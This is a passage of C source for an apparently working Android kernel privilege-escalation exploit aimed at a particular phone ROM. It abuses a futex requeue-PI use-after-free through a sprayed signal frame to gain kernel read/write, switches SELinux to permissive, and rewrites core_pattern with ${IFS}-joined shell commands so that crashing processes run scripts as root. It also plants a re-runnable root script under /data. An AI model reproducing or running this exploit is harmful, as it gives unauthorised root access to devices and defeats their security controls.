 * literal string `"id>/data/P;cat` (leading quote, unterminated) and exits.
 * Measured on this ROM (a71-lane11.md section 14).
 *
 * The fix is to keep the whole command in ONE whitespace-free token and let
 * the shell supply the separators from ${IFS}, which expands to " \t" after
 * word splitting has already happened:
 *
 *     sh -c id>/data/P;cat</proc/self/attr/current>>/data/P;ls${IFS}/data\>>…
 *
 * Nothing here needs a file on the filesystem, a shell script, Magisk, or even
 * an existing `su` -- that is what makes it usable on a stock boot.
 */
static int core_helper_cmd(char *out, int cap, int pid)
{
    int n = snprintf(out, cap,
        "|/system/bin/sh -c id>/data/P.%d;cat</proc/self/attr/current>>/data/P.%d;"
        "ls${IFS}/data>>/data/P.%d", pid, pid, pid);

    return (n > 0 && n < cap) ? n : -1;
}

/*
 * Bootstrapping privileged file access on a stock boot.
 *
 * A core_pattern helper runs with init_cred and no session keyring.  On this
 * device it *can* exec a script that already lives in /data/local/tmp (the page
 * cache serves the read) but every write it makes there lands as a 0-byte file,
 * and /data root is the only place writes actually stick.  /data root is also
 * the only place both sides can reach, so the helper creates a directory there
 * and hands it to us:
 *
 *   step 1  mkdir + chmod 777        (dir exists, but only root may write)
 *   step 2  chcon shell_data_file    (now u:r:shell:s0 may write too)
 *   step 3  the caller drops /r in it and re-points core_pattern at the script,
 *           so every later crash re-runs that script as uid 0
 *
 * Step 2 is not optional: a directory created by the helper inherits the /data
 * type, and `id > /data/.l11/probe` fails with EACCES from uid 2000 even at
 * 0777 while SELinux is enforcing.  Relabelled to shell_data_file (the type of
 * /data/local/tmp) the very same write succeeds - both measured on 2026-12-09.
 */
#define CORE_BOOT_DIR "/data/.l11"

static int core_boot_cmd(char *out, int cap)
{
    int n = snprintf(out, cap,
        "|/system/bin/sh -c mkdir${IFS}" CORE_BOOT_DIR
        ";chmod${IFS}777${IFS}" CORE_BOOT_DIR);

    return (n > 0 && n < cap) ? n : -1;
}

static int core_con_cmd(char *out, int cap)
{
    int n = snprintf(out, cap,
        "|/system/bin/sh -c chcon${IFS}u:object_r:shell_data_file:s0${IFS}"
        CORE_BOOT_DIR);

    return (n > 0 && n < cap) ? n : -1;
}

/*
 * Point core_pattern at @pat, crash a dumpable child, then wait up to
 * @polls * 50 ms for @proof to become readable.  Returns 1 if it did, 0 if the
 * helper stayed silent, -1 if the pattern could not be written at all.
 */
static int core_crash(const char *pat, const char *proof, int polls)
{
    pid_t p;
    int st = 0, got = 0;

    if (core_pattern_set(pat) != 0) {
        DBG("ash: crash: pattern write failed\n");
        return -1;
    }
    if (proof)
        unlink(proof);

    /*
     * The victim must be dumpable and die from a core-worthy signal.  A fork
     * of this static binary is enough: the pipe helper runs with kernel creds,
     * so the victim's own context is irrelevant.
     */
    p = fork();
    if (p == 0) {
        prctl(PR_SET_NAME, "l11-victim", 0, 0, 0);
        prctl(PR_SET_DUMPABLE, 1, 0, 0, 0);
        signal(SIGSEGV, SIG_DFL);
        kill(getpid(), SIGSEGV);
        _exit(1);
    }
    if (p < 0) {
        DBG("ash: crash: fork failed errno=%d\n", errno);
        return -1;
    }
    if (waitpid(p, &st, 0) < 0)
        DBG("ash: crash: waitpid errno=%d\n", errno);
    else
        DBG("ash: victim pid=%d reaped status=0x%x (sig=%d) pattern=\"%s\"\n",
            p, st, WIFSIGNALED(st) ? WTERMSIG(st) : 0, pat);

    if (!proof)
        return 0;
    for (int i = 0; i < polls && !got; i++) {
        int fd = open(proof, O_RDONLY);

        if (fd >= 0) {
            char pb[1024];
            int n = (int)read(fd, pb, sizeof pb - 1);

            close(fd);
            if (n > 0) {
                pb[n] = 0;
                DBG("ash: ---- %s ----\n%s\n", proof, pb);
                got = 1;
            }
        }
        if (!got)
            usleep(50000);
    }
    return got;
}

/*
 * Install a caller-supplied script as CORE_BOOT_DIR "/r".
 *
 * Called after core_bootstrap() has created a 0777, shell_data_file-labelled
 * directory at the root of /data: we are still uid 2000, but that directory is
 * ours to write, so the script that will be executed as root can be dropped in
 * from the exploit itself instead of needing a second run.
 */
static int core_install_root(const char *src)
{
    char dst[64];
    char buf[4096];
    int in, out;
    ssize_t n;
    long total = 0;

    snprintf(dst, sizeof dst, CORE_BOOT_DIR "/r");
    in = open(src, O_RDONLY | O_CLOEXEC);
    if (in < 0) {
        DBG("ash: boot: cannot open %s (errno=%d)\n", src, errno);
        return -1;
    }
    out = open(dst, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0755);
    if (out < 0) {
        DBG("ash: boot: cannot create %s (errno=%d)\n", dst, errno);
        close(in);
        return -1;
    }
    while ((n = read(in, buf, sizeof buf)) > 0) {
        ssize_t off = 0;

        while (off < n) {
            ssize_t w = write(out, buf + off, (size_t)(n - off));

            if (w <= 0) {
                DBG("ash: boot: write %s failed (errno=%d)\n", dst, errno);
                close(out);
                close(in);
                return -1;
            }
            off += w;
        }
        total += n;
    }
    close(out);
    close(in);
    chmod(dst, 0755);
    if (total == 0) {
        DBG("ash: boot: %s is empty - not installing an empty helper\n", src);
        unlink(dst);
        return -1;
    }
    DBG("ash: boot: installed %s -> %s (%ld bytes)\n", src, dst, total);
    return 0;
}

/* Stock bootstrap: a writable, shell-labelled directory at the root of /data. */
static int core_bootstrap(void)
{
    char pat[160];
    int i;

    if (core_boot_cmd(pat, sizeof pat) < 0) {
        DBG("ash: boot: command does not fit\n");
        return -1;
    }
    if (access(CORE_BOOT_DIR, W_OK) != 0) {
        DBG("ash: boot: \"%s\"\n", pat);
        (void)core_crash(pat, NULL, 0);
        for (i = 0; i < 60 && access(CORE_BOOT_DIR, W_OK) != 0; i++)
            usleep(50000);
        if (access(CORE_BOOT_DIR, W_OK) != 0) {
            DBG("ash: boot: helper did not create %s\n", CORE_BOOT_DIR);
            return -1;
        }
    } else {
        DBG("ash: boot: %s already writable\n", CORE_BOOT_DIR);
    }

    /* Always (re)label: the mode alone does not survive an enforcing switch. */
    if (core_con_cmd(pat, sizeof pat) < 0) {
        DBG("ash: boot: chcon does not fit\n");
        return -1;
    }
    DBG("ash: boot: \"%s\"\n", pat);
    (void)core_crash(pat, NULL, 0);
    DBG("ash: boot: %s ready for uid %d\n", CORE_BOOT_DIR, (int)getuid());
    return 0;
}

static void ash_stage2(void)
{
    unsigned char cp_save[CORE_BYTES];
    unsigned char buf[64], links[16], w[24];
    unsigned long misc = KADDR(OFF_ASHMEM_MISC);
    unsigned int enf = 0xdeadbeef, zero = 0, one = 1;
    char patbuf[160], rootpat[64], proof[64];
    const char *pat = getenv("L11_CORE_PAT");
    const char *eb = getenv("L11_BOOT");
    const char *kp = getenv("L11_KEEP_PERMISSIVE");
    int cns, saved_ok = 0, saved_len = 0, wrote = 0;
    int boot = (eb && strcmp(eb, "0")) ? 1 : 0;
    int keep_perm = (kp && strcmp(kp, "0")) ? 1 : 0;

    snprintf(proof, sizeof proof, "/data/P.%d", (int)getpid());
    if (!pat || !*pat) {
        if (core_helper_cmd(patbuf, sizeof patbuf, (int)getpid()) < 0) {
            DBG("ash: helper command does not fit\n");
            return;
        }
        pat = patbuf;
    }
    DBG("ash: helper pattern = \"%s\" (%d bytes)\n", pat, (int)strlen(pat));

    g_ash_dev_fd = open(g_ash_path, O_RDWR | O_CLOEXEC);
    if (g_ash_dev_fd < 0) {
        DBG("ash: gateway open failed errno=%d (%s)\n", errno, strerror(errno));
        return;
    }
    DBG("ash: gateway fd=%d opened through the fake fops\n", g_ash_dev_fd);
    ash_make_table(0, 0);                    /* live table: no configfs slots */

    memset(buf, 0, sizeof buf);
    if (ash_kread(KADDR(OFF_INIT_TASK + TSK_COMM), buf, 32) != 0 ||
        !strstr((char *)buf, "swapper")) {
        /*
         * The primitive is dead or the slide is wrong.  Do not return: fall
         * through to `done` so the saved core_pattern/ashmem state is put back
         * (both writes are harmless no-ops when the gateway is unusable) and
         * the failure is reported in one place.
         */
        DBG("ash: ARBITRARY KERNEL READ FAILED (table not installed?)\n");
        goto done;
    }
    DBG("ash: init_task.comm = \"%s\" -- ARBITRARY READ CONFIRMED\n", (char *)buf);
    ash_hexdump("ash: comm", buf, 16);

    if (ash_kread(KADDR(OFF_SELINUX_ENFORCING), &enf, 4) == 0)
        DBG("ash: selinux_enforcing = %u (sysfs says %d)\n", enf, read_enforce());

    /* ---- state of the core-dump machinery, before we touch anything ---- */
    memset(cp_save, 0, sizeof cp_save);
    if (ash_kread(KADDR(OFF_CORE), cp_save, CORE_BYTES) == 0) {
        saved_ok = 1;
        saved_len = (int)strnlen((char *)cp_save, CORE_BYTES - 1);
        DBG("ash: saved core_pattern, %d bytes\n", saved_len);
    } else {
        DBG("ash: cannot read the original core_pattern\n");
    }
    cns = core_report("pre ");
    if (core_arm_size(cns, (int)strlen(pat) + 1) != 0) {
        DBG("ash: refusing to crash a process into a broken allocator\n");
        goto done;
    }

    if (ash_kwrite(KADDR(OFF_SELINUX_ENFORCING), &zero, 4) == 0)
        DBG("ash: selinux_enforcing <- 0; /sys enforce = %d\n", read_enforce());
    else {
        DBG("ash: selinux_enforcing write FAILED\n");
        goto done;
    }

    if (core_pattern_set(pat) == 0) {
        wrote = 1;
        cns = core_report("after write");
    } else {
        DBG("ash: core_pattern write FAILED\n");
    }
    {
        /* shell-visible cross-check; this ROM's policy may deny the read */
        char s[160];
        int fd = open("/proc/sys/kernel/core_pattern", O_RDONLY);
        int n = -1;

        if (fd >= 0) {
            n = (int)read(fd, s, sizeof s - 1);
            close(fd);
        }
        if (n > 0) {
            s[n] = 0;
            if (s[n - 1] == '\n')
                s[n - 1] = 0;
            DBG("ash: /proc says \"%s\"\n", s);
        } else {
            DBG("ash: /proc read of core_pattern denied (errno=%d), not fatal\n",
                errno);
        }
    }

    if (getenv("L11_NODUMP")) {
        DBG("ash: dump test skipped (L11_NODUMP)%s\n",
            wrote ? "" : " - and the pattern write failed anyway");
        goto done;
    }

    /*
     * Stock-boot flow: no `su`, no Magisk, nothing pre-placed in /data.  Hand
     * ourselves a 0777 dir at the root of /data first, then -- if the caller
     * has already dropped a script in it -- re-point core_pattern at that
     * script so it becomes a re-runnable root primitive.
     */
    if (boot) {
        const char *rs = getenv("L11_ROOT_SH");
        char shpat[96];
        int ok = 0;

        core_bootstrap();
        /* L11_ROOT_SH=<path> installs that file as <dir>/r first; "1" means
         * "there is already one there, just run it". */
        if (rs && *rs && strcmp(rs, "1") != 0) {
            if (core_install_root(rs) != 0)
                DBG("ash: boot: root script NOT installed\n");
        }
        if (access(CORE_BOOT_DIR "/r", R_OK) == 0) {
            unlink(CORE_BOOT_DIR "/ready");
            /*
             * Run it through `sh` rather than letting the kernel exec the file
             * directly: one token, IFS supplies the space, so call_usermodehelper
             * hands sh exactly `sh /data/.l11/r`.  A direct `|/data/.l11/r`
             * worked on an earlier boot but stayed completely silent on this one,
             * with the victim taking ~1.2 s to reap - i.e. a helper started and
             * then did nothing.  Going through sh removes the variable.
             */
            snprintf(shpat, sizeof shpat,
                     "|/system/bin/sh -c sh${IFS}" CORE_BOOT_DIR "/r");
            DBG("ash: boot: running %s/r as root (via sh)\n", CORE_BOOT_DIR);
            ok = core_crash(shpat, CORE_BOOT_DIR "/ready", 200);
            if (!ok) {
                snprintf(rootpat, sizeof rootpat, "|" CORE_BOOT_DIR "/r");
                DBG("ash: boot: no receipt, retrying with direct exec\n");
                ok = core_crash(rootpat, CORE_BOOT_DIR "/ready", 200);
            }
            DBG("%s", ok ? "ash: boot: root script reported ready\n"
                         : "ash: boot: root script left no receipt\n");
        } else {
            DBG("ash: boot: %s/r absent; the dir is ready for the caller\n",
                CORE_BOOT_DIR);
        }
    }

    if (core_crash(pat, proof, 80) == 1)
        DBG("ash: ---- HELPER RAN AS ROOT ----\n");
    else
        DBG("ash: helper left no %s within 4 s (errno=%d)\n", proof, errno);

done:
    core_report("post-dump");
    if (keep_perm) {
        /*
         * The root channel started above is a kernel_t process; leaving the
         * LSM permissive is what makes it behave like a normal root shell for
         * file access under /data and /sdcard.  Re-run without the flag (or
         * run `setenforce 1` from the root shell) to close it again.
         */
        DBG("ash: selinux LEFT PERMISSIVE (L11_KEEP_PERMISSIVE)\n");
    } else {
        ash_kwrite(KADDR(OFF_SELINUX_ENFORCING), &one, 4);
        DBG("ash: selinux restored to enforcing=%d\n", read_enforce());
    }

    /*
     * Restore the saved *string*, never the raw 128 bytes: an even write of
     * 128 bytes stops one short of the NUL and reaches core_pattern+129.
     */
    if (saved_ok && saved_len > 0 && saved_len <= CORE_PAT_MAX) {
        if (core_pattern_set((char *)cp_save) == 0)
            DBG("ash: core_pattern restored\n");
        else
            DBG("ash: core_pattern NOT restored\n");
    } else if (core_pattern_set("core") == 0) {
        DBG("ash: core_pattern reset to \"core\" (saved value unusable)\n");
    }
    core_report("final");

    /*
     * Put ashmem_misc.fops back and repair the miscdevice list: writing the
     * fops pointer leaves the byte after the pointer untouched and zeroes the
     * one after that, so write fops+list.next+list.prev together.
     */
    if (ash_kread(misc + 0x18, links, 16) == 0) {
        put64le(w, 0, KADDR(OFF_ASHMEM_FOPS));
        memcpy(w + 8, links, 16);
        if (ash_kwrite(misc + 0x10, w, 24) == 0)
            DBG("ash: ashmem_misc.fops restored, misc list intact\n");
        else
            DBG("ash: fops restore FAILED (table left installed)\n");
    } else {
        DBG("ash: cannot read misc list; table left installed\n");
    }
}


/* ---------------------------------------------------------------- globals */

static unsigned long g_spray[SPRAY_QWORDS]; /* the whole fpsimd vregs block */
static unsigned long g_waiter, g_lock, g_task; /* fake waiter / fake lock / wake target */
static volatile unsigned long g_frame;      /* set by the handler: ucp-0x80 */
static volatile int g_check;                /* 1 = calibration send */
static volatile int g_stacked;              /* 1 = spray + window armed */
static int g_store_fd = -1;
static pid_t g_pid;

static char g_hstack[0x10000] __attribute__((aligned(16)));
unsigned long g_hstack_top;                 /* loaded by the trampoline */

static unsigned g_cal_pgoff[16];

/* calibration record, printed by main once the thread is parked */
static unsigned g_cal_used;
static long g_cal_size;

/* ---------------------------------------------------------------- logging */

/*
 * Everything in this file is unbuffered once L11_DETACH=1 is in effect: a
 * panic takes the phone down with no chance to flush, and the last lines in
 * /data/local/tmp/l11.out are the evidence we get to keep.
 */

/* Read /proc/self/task/<tid>/comm: the comm self-test's only observable. */
static void show_comm(const char *tag, int tid)
{
    char path[64], buf[64];
    int fd, n;

    snprintf(path, sizeof path, "/proc/self/task/%d/comm", tid);
    fd = open(path, O_RDONLY);
    if (fd < 0) {
        DBG("%s comm(%d): open errno=%d\n", tag, tid, errno);
        return;
    }
    n = (int)read(fd, buf, sizeof buf - 1);
    close(fd);
    if (n < 0)
        n = 0;
    buf[n] = 0;
    while (n > 0 && (buf[n - 1] == '\n' || buf[n - 1] == 0))
        buf[--n] = 0;
    DBG("%s comm(%d) = \"%s\" (%d bytes)\n", tag, tid, buf, n);
}

static int read_enforce(void)
{
    int fd = open("/sys/fs/selinux/enforce", O_RDONLY);
    char c = 0;
    if (fd < 0)
        return -1;
    if (read(fd, &c, 1) != 1)
        c = '?';
    close(fd);
    return c - '0';
}

/* ---------------------------------------------------------------- handler */

void l11_body(void *sig, void *info, void *ucp);
extern void l11_tramp(void);

__asm__(
    ".text\n"
    ".global l11_tramp\n"
    ".type l11_tramp, %function\n"
    "l11_tramp:\n"
    "  mov  x19, sp\n"                 /* sp = frame the kernel gave us */
    "  adrp x9, g_hstack_top\n"
    "  add  x9, x9, :lo12:g_hstack_top\n"
    "  ldr  x9, [x9]\n"
    "  mov  sp, x9\n"                  /* leave the page we are about to punch */
    "  bl   l11_body\n"
    "  mov  sp, x19\n"                 /* frame, exactly: rt_sigreturn needs sp&15==0 */
    "  mov  x8, #139\n"                /* __NR_rt_sigreturn */
    "  svc  #0\n"
    "  brk  #0\n"                      /* unreachable */
    ".size l11_tramp, .-l11_tramp\n");

static unsigned long *find_vregs(char *ucp)
{
    for (int i = 0; i <= 0x800; i += 4) {
        unsigned int magic;
        memcpy(&magic, ucp + i, 4);
        if (magic == FPSIMD_MAGIC)
            return (unsigned long *)(ucp + i + VREGS_OFF);
    }
    return NULL;
}

void l11_body(void *sig, void *info, void *ucp)
{
    (void)sig; (void)info;
    g_frame = (unsigned long)ucp - FRAME_OFF;
    if (g_check)
        return;                        /* calibration: no spray, no MAP_FIXED */

    unsigned long *v = find_vregs((char *)ucp);
    if (!v) {
        static const char msg[] = "[l11] fpsimd magic not found\n";
        (void)!write(2, msg, sizeof msg - 1);
        _exit(3);
    }
    DBG("handler: frame=0x%lx pgoff=0x%x vregs=%p (base=0x%lx)\n",
        g_frame, (unsigned)(g_frame & 0xFFFUL), (void *)v,
        g_frame + FRAME_OFF + (unsigned long)((char *)v - (char *)ucp));
    for (int i = 0; i < SPRAY_QWORDS; i++)
        v[i] = g_spray[i];             /* full 512-byte block, lock included */

    /* Drop the file page we are about to map back in, so the later read faults
     * on a real UFS read instead of hitting the page cache. */
    if (posix_fadvise(g_store_fd, 0x1000, 0x1000, POSIX_FADV_DONTNEED) != 0) {
        static const char msg[] = "[l11] fadvise failed\n";
        (void)!write(2, msg, sizeof msg - 1);
        _exit(4);
    }
    unsigned long low = g_frame & ~0xFFFUL;
    DBG("handler: spray in frame; MAP_FIXED 0x%lx over the punched page\n", low);
    void *r = mmap((void *)low, 0x1000, PROT_READ | PROT_WRITE,
                   MAP_PRIVATE | MAP_FIXED, g_store_fd, 0x1000);
    if (r == MAP_FAILED) {
        static const char msg[] = "[l11] MAP_FIXED failed\n";
        (void)!write(2, msg, sizeof msg - 1);
        _exit(5);
    }
    g_stacked = 1;
    DBG("handler: armed; rt_sigreturn will copy vregs then fault on uc_stack\n");
    /* Nothing may syscall in W from here until the consumer has run. */
}

/* ---------------------------------------------------------------- helpers */

static long futex6(volatile int *u, int op, int val, void *to,
                   volatile int *u2, int v3)
{
    return syscall(SYS_futex, (void *)u, op | FUTEX_PRIVATE_FLAG, (long)val,
                   to, (void *)u2, (long)v3);
}

/* FUTEX_CMP_REQUEUE_PI: arg3 = nr_wake, arg4 = nr_requeue (an integer, NOT a
 * timeout), arg5 = uaddr2, arg6 = cmpval.  The reference port passed a
 * timespec here and therefore never got -EDEADLK. */
static long cmp_requeue_pi(volatile int *wait, volatile int *target, int cmpval)
{
    return syscall(SYS_futex, (void *)wait,
                   FUTEX_CMP_REQUEUE_PI | FUTEX_PRIVATE_FLAG,
                   1L, 0L, (void *)target, (long)cmpval);
}

static long l11_tid(void) { return syscall(SYS_gettid); }

static void spin_ms(volatile int *p, int want, int ms)
{
    struct timespec t0, t1;
    clock_gettime(CLOCK_MONOTONIC, &t0);
    while (__atomic_load_n(p, __ATOMIC_ACQUIRE) != want) {
        clock_gettime(CLOCK_MONOTONIC, &t1);
        long el = (t1.tv_sec - t0.tv_sec) * 1000 + (t1.tv_nsec - t0.tv_nsec) / 1000000;
        if (el >= ms)
            return;
        sched_yield();
    }
}

static void pin_core(void)
{
    const char *v = getenv("L11_CORE");
    if (!v || !*v)
        return;
    int c = atoi(v);
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(c, &set);
    sched_setaffinity(0, sizeof set, &set);
}

static int setup_store(void)
{
    unlink(STORE_PATH);
    g_store_fd = open(STORE_PATH, O_RDWR | O_CREAT | O_TRUNC, 0666);
    if (g_store_fd < 0) {
        perror("open store");
        return -1;
    }
    if (ftruncate(g_store_fd, STORE_FILE_SIZE) != 0) {
        perror("ftruncate");
        return -1;
    }
    char buf[0x1000];
    memset(buf, 0, sizeof buf);
    for (unsigned long off = 0; off < STORE_FILE_SIZE; off += sizeof buf) {
        if (pwrite(g_store_fd, buf, sizeof buf, off) != (ssize_t)sizeof buf) {
            perror("pwrite");
            return -1;
        }
    }
    if (fsync(g_store_fd) != 0) {
        perror("fsync");
        return -1;
    }
    return 0;
}

/* Altstack + frame-offset calibration.  Records only; never prints from W. */
static int setup_altstack(void)
{
    void *A = mmap(NULL, MAP_FILE_LEN, PROT_READ | PROT_WRITE,
                   MAP_PRIVATE, g_store_fd, 0);
    if (A == MAP_FAILED) {
        perror("mmap altstack");
        return -1;
    }
    long size = (long)SS_SIZE;
    g_cal_used = 0;
    for (int i = 0; i < 10; i++) {
        stack_t ss;
        memset(&ss, 0, sizeof ss);
        ss.ss_sp = A;
        ss.ss_size = size;
        ss.ss_flags = 0;
        if (sigaltstack(&ss, NULL) != 0) {
            perror("sigaltstack");
            return -1;
        }
        g_cal_pgoff[g_cal_used++] = 0;
        g_check = 1;
        syscall(SYS_tgkill, g_pid, l11_tid(), SIGUSR1);
        g_check = 0;
        unsigned pgoff = (unsigned)(g_frame & 0xFFFUL);
        g_cal_pgoff[g_cal_used - 1] = pgoff;
        if (pgoff == WANT_PGOFF) {
            g_cal_size = size;
            return 0;
        }
        long d = (long)pgoff - (long)WANT_PGOFF;
        if (d > 0x800)  d -= 0x1000;
        if (d < -0x800) d += 0x1000;
        size -= d;
        if (size + 0x1000 < (long)SS_SIZE || size > (long)SS_SIZE + 0x1000) {
            fprintf(stderr, "[l11] ss_size out of window (%ld)\n", size);
            return -1;
        }
    }
    fprintf(stderr, "[l11] calibration did not converge\n");
    return -1;
}

/* ---------------------------------------------------------------- state */

struct l11_state {
    volatile int f_wait, f_target, f_chain;
    volatile int w_chain, o_target, w_ready, fire, stop;
    volatile int w_tid;
    unsigned long victim, payload;
    int layout;
    int victim_self;            /* victim = leaked current + TSK_COMM */
    /* filled in by W after the perf leak, read back by main for the log */
    unsigned long top, cur, waiter, lock, victim_res;
};
static struct l11_state S;

/*
 * Park a thread for good.
 *
 * Block the catchable "please die" signals first: a stray SIGTERM/SIGINT would
 * otherwise run the default action -> do_exit() -> exit_pi_state_list() ->
 * the woken, and unpaced, remove_waiter() chain walk over the sprayed waiter.
 * SIGKILL stays fatal, so after a run the rule is "reboot", never "kill".
 */
static void park_forever(void)
{
    sigset_t s;

    sigemptyset(&s);
    sigaddset(&s, SIGTERM);
    sigaddset(&s, SIGINT);
    sigaddset(&s, SIGHUP);
    sigaddset(&s, SIGQUIT);
    sigaddset(&s, SIGUSR1);
    sigprocmask(SIG_BLOCK, &s, NULL);
    for (;;)
        pause();
}

/*
 * Exiting while O is blocked in FUTEX_LOCK_PI makes its cancellation cleanup
 * run rt_mutex_cleanup_proxy_lock() -> remove_waiter() -> the chain walk over
 * W's already-sprayed waiter.  That is a *second*, unpaced consume which would
 * hit the residue left in the fake lock, so by default we park forever instead
 * of letting the process tear down.  Reboot to return to a clean kernel state.
 */
static void hold_forever(void)
{
    const char *h = getenv("L11_HOLD");

    if (h && h[0] == '0')
        return;
    printf("[l11] holding pid=%d; reboot to clean (L11_HOLD=0 to exit)\n", g_pid);
    park_forever();
}

/*
 * L11_DETACH=1 forks into the background with stdio on
 * /data/local/tmp/l11.out, so adb can query the result while the parent
 * process keeps holding.  Must run before any thread is created.
 */
static void detach_if_requested(void)
{
    const char *d = getenv("L11_DETACH");

    if (!d || d[0] != '1')
        return;
    fflush(stdout);
    fflush(stderr);
    pid_t p = fork();
    if (p < 0) {
        perror("fork");
        return;
    }
    if (p > 0)
        _exit(0);
    setsid();
    int fd = open("/data/local/tmp/l11.out", O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd >= 0) {
        dup2(fd, 1);
        dup2(fd, 2);
        if (fd > 2)
            close(fd);
    }
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stderr, NULL, _IONBF, 0);
    g_pid = getpid();
    DBG("detached: pid=%d pgid=%d\n", g_pid, (int)getpgrp());
}

/*
 * Build the full 512-byte vregs block (a71-lane11.md section 11.3).
 *
 * ENTIRE block (whiteboard, base = g_waiter - 0xe0 = top - 0x390):
 *   base + 0x00  fake rt_mutex L          (spray[0..3])
 *   base + 0x40  spare / rb_next padding  (spray[8..10] must stay zero)
 *   base + 0xe0  fake rt_mutex_waiter     (spray[28..37])
 * The waiter is pinned by task->pi_blocked_on; everything below it is ours.
 */
static void dump_spray(void)
{
    for (int r = 0; r < SPRAY_QWORDS; r += 8) {
        DBG("spray[%2d] %016lx %016lx %016lx %016lx %016lx %016lx %016lx %016lx\n",
            r, g_spray[r], g_spray[r+1], g_spray[r+2], g_spray[r+3],
            g_spray[r+4], g_spray[r+5], g_spray[r+6], g_spray[r+7]);
    }
}

static void build_spray(int layout)
{
    unsigned long V = S.victim, P = S.payload;

    memset(g_spray, 0, sizeof g_spray);

    /*
     * Fake rt_mutex at the bottom of the copied block.  Layout verified
     * against struct rt_mutex (wait_lock 0, rb_root 8, rb_leftmost 0x10,
     * owner 0x18) and against _raw_spin_trylock() in the shipped Image
     * (16-bit halves must be equal; an all-zero word locks fine).
     */
    g_spray[LIDX_LOCK]     = 0;         /* L+0x00 wait_lock              */
    g_spray[LIDX_RBROOT]   = 0;         /* L+0x08 waiters.rb_root.rb_node */
    g_spray[LIDX_LEFTMOST] = g_waiter;  /* L+0x10 waiters.rb_leftmost    */
    g_spray[LIDX_OWNER]    = 0;         /* L+0x18 owner = NULL           */

    /*
     * Fake rt_mutex_waiter (52 bytes, but only these fields are read):
     *   +0x30 task   : never dereferenced (prerequeue == top), kept valid
     *   +0x38 lock   : must equal L or rt_mutex_top_waiter() BUG_ONs
     *   +0x40 prio   : must differ from task->prio or the chain never runs
     */
    g_spray[WAITER_IDX + 6] = g_task;
    g_spray[WAITER_IDX + 7] = g_lock;
    g_spray[WAITER_IDX + 8] = 130;
    g_spray[WAITER_IDX + 9] = 0;

    switch (layout) {
    case 0:                    /* *V = P, parasitic *(P) = (V-8)|1 */
        g_spray[WAITER_IDX + 0] = (V - 8) | 1UL;
        g_spray[WAITER_IDX + 1] = P;
        g_spray[WAITER_IDX + 2] = 0;
        break;
    case 1:                    /* *V = P, parasitic *(P+8 or P+0x10) = V */
        g_spray[WAITER_IDX + 0] = P;
        g_spray[WAITER_IDX + 1] = 0;
        g_spray[WAITER_IDX + 2] = V;
        break;
    case 2:                    /* *V = 0, no parasitic write */
        g_spray[WAITER_IDX + 0] = V - 8;
        g_spray[WAITER_IDX + 1] = 0;
        g_spray[WAITER_IDX + 2] = 0;
        break;
    }
}

static void *w_thread(void *arg)
{
    (void)arg;
    pin_core();
    S.w_tid = (int)l11_tid();
    prctl(PR_SET_NAME, "L11CAN", 0, 0, 0);   /* 6 chars: an 8-byte zero clears it */

    if (futex6(&S.f_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0) != 0) {
        DBG("W: LOCK_PI(chain) errno=%d\n", errno);
        return NULL;
    }
    __atomic_store_n(&S.w_chain, 1, __ATOMIC_RELEASE);

    spin_ms(&S.o_target, 1, 3000);

    struct timespec to;
    clock_gettime(CLOCK_MONOTONIC, &to);
    to.tv_sec += 1;   /* upstream uses 1 s; the -EDEADLK rollback deliberately
                       * does not wake this waiter (futex_requeue breaks before
                       * requeue_futex), so W always returns by timeout. */
    __atomic_store_n(&S.w_ready, 1, __ATOMIC_RELEASE);
    long r = futex6(&S.f_wait, FUTEX_WAIT_REQUEUE_PI, 0, &to, &S.f_target, 0);
    int e = errno;
    /* UAF is live from here on: W->pi_blocked_on dangles. */
    DBG("W: WAIT_REQUEUE_PI ret=%ld errno=%d (dangling pi_blocked_on is live)\n", r, e);

    spin_ms(&S.fire, 1, 3000);
    if (__atomic_load_n(&S.stop, __ATOMIC_ACQUIRE))
        return NULL;

    /*
     * Leak our own kernel-stack top and current before spraying.  This runs
     * after the -EDEADLK rollback, so pi_blocked_on is already dangling
     * (harmless until the consumer runs).  pid=0 samples this very thread.
     */
    unsigned long top = 0, cur = 0;
    int tc = 0, cc = 0;
    DBG("W: tid=%d, leaking stack top + current via perf\n", S.w_tid);
    if (leak_anchors(&top, &cur, &tc, &cc) != 0) {
        DBG("W: perf leak unavailable (errno=%d)\n", errno);
        park_forever();
    }
    DBG("W: samples=%d top=0x%lx (%d votes) current=0x%lx (%d votes)\n",
        g_perf_samples, top, tc, cur, cc);
    for (int i = 0; i < g_top_n; i++)
        DBG("W:   top[%d] = 0x%lx x%d\n", i, g_top_vote[i], g_top_cnt[i]);
    for (int i = 0; i < g_cur_n; i++)
        DBG("W:   cur[%d] = 0x%lx x%d\n", i, g_cur_vote[i], g_cur_cnt[i]);
    if (!top || !cur || tc < g_perf_samples / 4 || cc < g_perf_samples / 4) {
        DBG("W: leak not confident; refusing to spray\n");
        park_forever();
    }
    if (top & 0x3fffUL) {
        DBG("W: leaked top 0x%lx is not 16K aligned; refusing\n", top);
        park_forever();
    }

    if (S.victim_self) {
        S.victim = cur + TSK_COMM;
        S.layout = 2;
        DBG("W: self-target: victim = current + 0x%lx = 0x%lx\n",
            TSK_COMM, S.victim);
    }
    g_waiter = top - WAITER_FROM_TOP;
    g_lock   = top - LOCK_FROM_TOP;
    g_task   = cur;
    S.top = top;
    S.cur = cur;
    S.waiter = g_waiter;
    S.lock = g_lock;
    S.victim_res = S.victim;
    build_spray(S.layout);
    DBG("W: waiter=0x%lx lock=0x%lx (lock+0x10 must hold waiter)\n",
        g_waiter, g_lock);
    DBG("W: victim=0x%lx payload=0x%lx layout=%d\n",
        S.victim, S.payload, S.layout);
    dump_spray();

    if (setup_altstack() != 0)
        park_forever();
    DBG("W: altstack ready (ss_size=0x%lx tries=%u pgoff=%u)\n",
        g_cal_size, g_cal_used, g_cal_pgoff[g_cal_used ? g_cal_used - 1 : 0]);

    /* Final send: the handler sprays, MAP_FIXEDs and parks us in the fault.
     * This call does not return until the disk read has completed. */
    DBG("W: arming -> tgkill(SIGUSR1)\n");
    syscall(SYS_tgkill, g_pid, l11_tid(), SIGUSR1);
    DBG("W: back from the fault (window closed)\n");

    /*
     * The window is over.  No further use of the (now dead) waiter.
     *
     * Do NOT return from this thread.  W is still the owner of f_chain, and
     * do_exit() -> exit_pi_state_list() releases that PI futex and wakes O's
     * LOCK_PI(f_chain).  O cannot take the lock, so futex_lock_pi() runs
